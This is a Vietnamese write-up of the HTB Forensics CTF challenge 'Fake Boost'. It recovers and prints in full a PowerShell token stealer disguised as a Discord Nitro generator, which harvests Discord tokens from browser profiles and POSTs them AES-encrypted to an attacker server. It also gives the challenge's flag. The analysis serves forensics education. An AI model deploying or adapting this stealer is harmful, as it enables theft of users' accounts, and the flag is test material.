---
title: "Fake Boost"
description: "In the shadow of The Fray, a new test called &quot;Fake Boost&quot; whispers promises of free Discord Nitro perks. It&039;s a trap, set in a world where..."
pubDate: 2026-04-01
lang: vi
category: writeup
ctf: "HTB Forensics"
difficulty: "Easy"
tags:
  - "Writeup"
  - "Forensics"
  - "HTB"
  - "Easy"
cover: "/images/covers/htb.jpg"
---

### 1. Analysis
* **Given:** một file pcapng tên `capture.pcapng`.
* **Description:** Trong bóng tối của The Fray, một thử thách mới mang tên "Fake Boost" hứa hẹn mang lại các đặc quyền Discord Nitro miễn phí. Đây là một cái bẫy đặt khi trong thế giới nơi không có gì là miễn phí. Khi các phe phái xung đột và liên minh liên tục thay đổi, sự thật đằng sau Fake Boost có thể là chìa khóa của sống còn hay sụp đổ. Liệu phe của bạn có nhìn thấu được màn lừa đảo này không? KORP™ thách thức bạn phân biệt thật giả trong thử thách đầy mưu mẹo này.
* **Hints:**   
    * Không có gợi ý

### 2. Investigation
#### U GET WHAT U PAY FOR
Đề cho ta một file pcapng, mở bằng `Wireshark` để kiểm tra.

Follow `HTTP stream`, ta thấy một **GET** request tải về một chương trình tên `freediscordnitro`, bên trong chương trình là một payload mã hóa base64 như sau:

![](/images/posts/fake-boost/2026-04-01_17-52.png)

Dùng CyberChef decode traffic này ta thu được một script độc hại cùng phần 1 của flag được hardcode ngay trong code:
<details>

```powershell
$URL = "http://192.168.116.135:8080/rj1893rj1joijdkajwda"

function Steal {
    param (
        [string]$path
    )

    $tokens = @()

    try {
        Get-ChildItem -Path $path -File -Recurse -Force | ForEach-Object {
            
            try {
                $fileContent = Get-Content -Path $_.FullName -Raw -ErrorAction Stop

                foreach ($regex in @('[\w-]{26}\.[\w-]{6}\.[\w-]{25,110}', 'mfa\.[\w-]{80,95}')) {
                    $tokens += $fileContent | Select-String -Pattern $regex -AllMatches | ForEach-Object {
                        $_.Matches.Value
                    }
                }
            } catch {}
        }
    } catch {}

    return $tokens
}

function GenerateDiscordNitroCodes {
    param (
        [int]$numberOfCodes = 10,
        [int]$codeLength = 16
    )

    $chars = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789'
    $codes = @()

    for ($i = 0; $i -lt $numberOfCodes; $i++) {
        $code = -join (1..$codeLength | ForEach-Object { Get-Random -InputObject $chars.ToCharArray() })
        $codes += $code
    }

    return $codes
}

function Get-DiscordUserInfo {
    [CmdletBinding()]
    Param (
        [Parameter(Mandatory = $true)]
        [string]$Token
    )

    process {
        try {
            $Headers = @{
                "Authorization" = $Token
                "Content-Type" = "application/json"
                "User-Agent" = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Edge/91.0.864.48 Safari/537.36"
            }

            $Uri = "https://discord.com/api/v9/users/@me"

            $Response = Invoke-RestMethod -Uri $Uri -Method Get -Headers $Headers
            return $Response
        }
        catch {}
    }
}

function Create-AesManagedObject($key, $IV, $mode) {
    $aesManaged = New-Object "System.Security.Cryptography.AesManaged"

    if ($mode="CBC") { $aesManaged.Mode = [System.Security.Cryptography.CipherMode]::CBC }
    elseif ($mode="CFB") {$aesManaged.Mode = [System.Security.Cryptography.CipherMode]::CFB}
    elseif ($mode="CTS") {$aesManaged.Mode = [System.Security.Cryptography.CipherMode]::CTS}
    elseif ($mode="ECB") {$aesManaged.Mode = [System.Security.Cryptography.CipherMode]::ECB}
    elseif ($mode="OFB"){$aesManaged.Mode = [System.Security.Cryptography.CipherMode]::OFB}


    $aesManaged.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7
    $aesManaged.BlockSize = 128
    $aesManaged.KeySize = 256
    if ($IV) {
        if ($IV.getType().Name -eq "String") {
            $aesManaged.IV = [System.Convert]::FromBase64String($IV)
        }
        else {
            $aesManaged.IV = $IV
        }
    }
    if ($key) {
        if ($key.getType().Name -eq "String") {
            $aesManaged.Key = [System.Convert]::FromBase64String($key)
        }
        else {
            $aesManaged.Key = $key
        }
    }
    $aesManaged
}

function Encrypt-String($key, $plaintext) {
    $bytes = [System.Text.Encoding]::UTF8.GetBytes($plaintext)
    $aesManaged = Create-AesManagedObject $key
    $encryptor = $aesManaged.CreateEncryptor()
    $encryptedData = $encryptor.TransformFinalBlock($bytes, 0, $bytes.Length);
    [byte[]] $fullData = $aesManaged.IV + $encryptedData
    [System.Convert]::ToBase64String($fullData)
}

Write-Host "
______              ______ _                       _   _   _ _ _               _____  _____  _____   ___ 
|  ___|             |  _  (_)                     | | | \ | (_) |             / __  \|  _  |/ __  \ /   |
| |_ _ __ ___  ___  | | | |_ ___  ___ ___  _ __ __| | |  \| |_| |_ _ __ ___   `' / /'| |/' |`' / /'/ /| |
|  _| '__/ _ \/ _ \ | | | | / __|/ __/ _ \| '__/ _` | | . ` | | __| '__/ _ \    / /  |  /| |  / / / /_| |
| | | | |  __/  __/ | |/ /| \__ \ (_| (_) | | | (_| | | |\  | | |_| | | (_) | ./ /___\ |_/ /./ /__\___  |
\_| |_|  \___|\___| |___/ |_|___/\___\___/|_|  \__,_| \_| \_/_|\__|_|  \___/  \_____/ \___/ \_____/   |_/
                                                                                                         
                                                                                                         "
Write-Host "Generating Discord nitro keys! Please be patient..."

$local = $env:LOCALAPPDATA
$roaming = $env:APPDATA
$part1 = "SFRCe2ZyMzNfTjE3cjBHM25fM3hwMDUzZCFf"

$paths = @{
    'Google Chrome' = "$local\Google\Chrome\User Data\Default"
    'Brave' = "$local\BraveSoftware\Brave-Browser\User Data\Default\"
    'Opera' = "$roaming\Opera Software\Opera Stable"
    'Firefox' = "$roaming\Mozilla\Firefox\Profiles"
}

$headers = @{
    'Content-Type' = 'application/json'
    'User-Agent' = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Edge/91.0.864.48 Safari/537.36'
}

$allTokens = @()
foreach ($platform in $paths.Keys) {
    $currentPath = $paths[$platform]

    if (-not (Test-Path $currentPath -PathType Container)) {continue}

    $tokens = Steal -path $currentPath
    $allTokens += $tokens
}

$userInfos = @()
foreach ($token in $allTokens) {
    $userInfo = Get-DiscordUserInfo -Token $token
    if ($userInfo) {
        $userDetails = [PSCustomObject]@{
            ID = $userInfo.id
            Email = $userInfo.email
            GlobalName = $userInfo.global_name
            Token = $token
        }
        $userInfos += $userDetails
    }
}

$AES_KEY = "Y1dwaHJOVGs5d2dXWjkzdDE5amF5cW5sYUR1SWVGS2k="
$payload = $userInfos | ConvertTo-Json -Depth 10
$encryptedData = Encrypt-String -key $AES_KEY -plaintext $payload

try {
    $headers = @{
        'Content-Type' = 'text/plain'
        'User-Agent' = 'Mozilla/5.0'
    }
    Invoke-RestMethod -Uri $URL -Method Post -Headers $headers -Body $encryptedData
}
catch {}

Write-Host "Success! Discord Nitro Keys:"
$keys = GenerateDiscordNitroCodes -numberOfCodes 5 -codeLength 16
$keys | ForEach-Object { Write-Output $_ }
```

</details>

Phân tích đoạn code PowerShell:
1. Ngay đầu script có phần đầu của flag được hardcode trong biến `$part1 = "SFRCe2ZyMzNfTjE3cjBHM25fM3hwMDUzZCFf"`.
    
    ![](/images/posts/fake-boost/2026-03-26_21-58_1.png)

   * Decode chuỗi b64 này cho ta nửa đầu của flag: `HTB{fr33_N17r0G3n_3xp053d!_`

2. Trong hàm `Create-AesManagedObject`, ta thấy attacker dùng `AES-256`:
   * **Mode:** `CBC`. **Lưu ý:** Nhìn qua có vẻ malware dùng đủ mọi mode, nhưng nếu để ý kỹ sẽ thấy attacker đang gán giá trị cho biến `$mode` thay vì so sánh với chuỗi `CBC`, nên nhánh `if` đầu tiên luôn trả về `True` và mấy nhánh `elseif` phía sau không có tác dụng gì:
   ```powershell
   if ($mode="CBC") { $aesManaged.Mode = [System.Security.Cryptography.CipherMode]::CBC }
   ```
   * **Padding:** `PKCS7`. 
   * **AES Key:** Ngoài ra ta cũng thấy AES_KEY được hardcode là `Y1dwaHJOVGs5d2dXWjkzdDE5amF5cW5sYUR1SWVGS2k=`
  
3. Malware hoạt động theo luồng sau:
* **GenerateDiscordNitroCodes:** Nó in ra một banner ASCII và gọi hàm `GenerateDiscordNitroCodes` để in các chuỗi ngẫu nhiên 16 ký tự ra console, đánh lừa nạn nhân tin rằng đây là mã Discord Nitro miễn phí thật.
* **Steal:** Hàm `Steal` duyệt qua các thư mục `User Data` của các trình duyệt: Chrome, Brave, Opera, Firefox, rồi dùng regex để tìm token.
* **Validation:** Với mỗi token tìm được, nó gọi `Get-DiscordUserInfo` để gửi một `GET` request tới `discord.com/api/v9/users/@me`. Bước này vừa xác thực token, vừa lấy ra `ID`, `Email` và `GlobalName` của nạn nhân.
* **Exfiltration:**
    * Thông tin người dùng được chuyển thành JSON payload.
    * Payload được đưa vào `Encrypt-String`. Hàm này tạo một IV ngẫu nhiên, mã hóa dữ liệu rồi ghép ciphertext sau IV: `$fullData = $aesManaged.IV + $encryptedData`.
    * Note: Vì attacker ghép dữ liệu ngay sau AES IV nên ta biết 16 byte đầu của payload cuối cùng sẽ được cắt ra làm AES IV.
    * Cuối cùng, nó exfiltrate payload base64 này bằng cách gửi một HTTP `POST` request tới server của attacker tại `http://192.168.116.135:8080/rj1893rj1joijdkajwda`.

Giờ ta tìm traffic gửi tới server của attacker:

![](/images/posts/fake-boost/2026-04-01_18-35.png)

Ta thu được payload mã hóa base64:
```bash
bEG+rGcRyYKeqlzXb0QVVRvFp5E9vmlSSG3pvDTAGoba05Uxvepwv++0uWe1Mn4LiIInZiNC/ES1tS7Smzmbc99Vcd9h51KgA5Rs1t8T55Er5ic4FloBzQ7tpinw99kC380WRaWcq1Cc8iQ6lZBP/yqJuLsfLTpSY3yIeSwq8Z9tusv5uWvd9E9V0Hh2Bwk5LDMYnywZw64hsH8yuE/u/lMvP4gb+OsHHBPcWXqdb4DliwhWwblDhJB4022UC2eEMI0fcHe1xBzBSNyY8xqpoyaAaRHiTxTZaLkrfhDUgm+c0zOEN8byhOifZhCJqS7tfoTHUL4Vh+1AeBTTUTprtdbmq3YUhX6ADTrEBi5gXQbSI5r1wz3r37A71Z4pHHnAoJTO0urqIChpBihFWfYsdoMmO77vZmdNPDo1Ug2jynZzQ/NkrcoNArBNIfboiBnbmCvFc1xwHFGL4JPdje8s3cM2KP2EDL3799VqJw3lWoFX0oBgkFi+DRKfom20XdECpIzW9idJ0eurxLxeGS4JI3n3jl4fIVDzwvdYr+h6uiBUReApqRe1BasR8enV4aNo+IvsdnhzRih+rpqdtCTWTjlzUXE0YSTknxiRiBfYttRulO6zx4SvJNpZ1qOkS1UW20/2xUO3yy76Wh9JPDCV7OMvIhEHDFh/F/jvR2yt9RTFId+zRt12Bfyjbi8ret7QN07dlpIcppKKI8yNzqB4FA==
```

Dùng CyberChef, ta dễ dàng giải mã payload:

![](/images/posts/fake-boost/2026-04-01_18-38.png)

![](/images/posts/fake-boost/2026-03-26_21-58.png)

Phần email trông giống một chuỗi base64. Decode nó ra ta được phần thứ hai của flag: `b3W4r3_0f_T00_g00d_2_b3_7ru3_0ff3r5}`

## 3. Solution
1. **Kết quả:** Flag là `HTB{fr33_N17r0G3n_3xp053d!_b3W4r3_0f_T00_g00d_2_b3_7ru3_0ff3r5}`
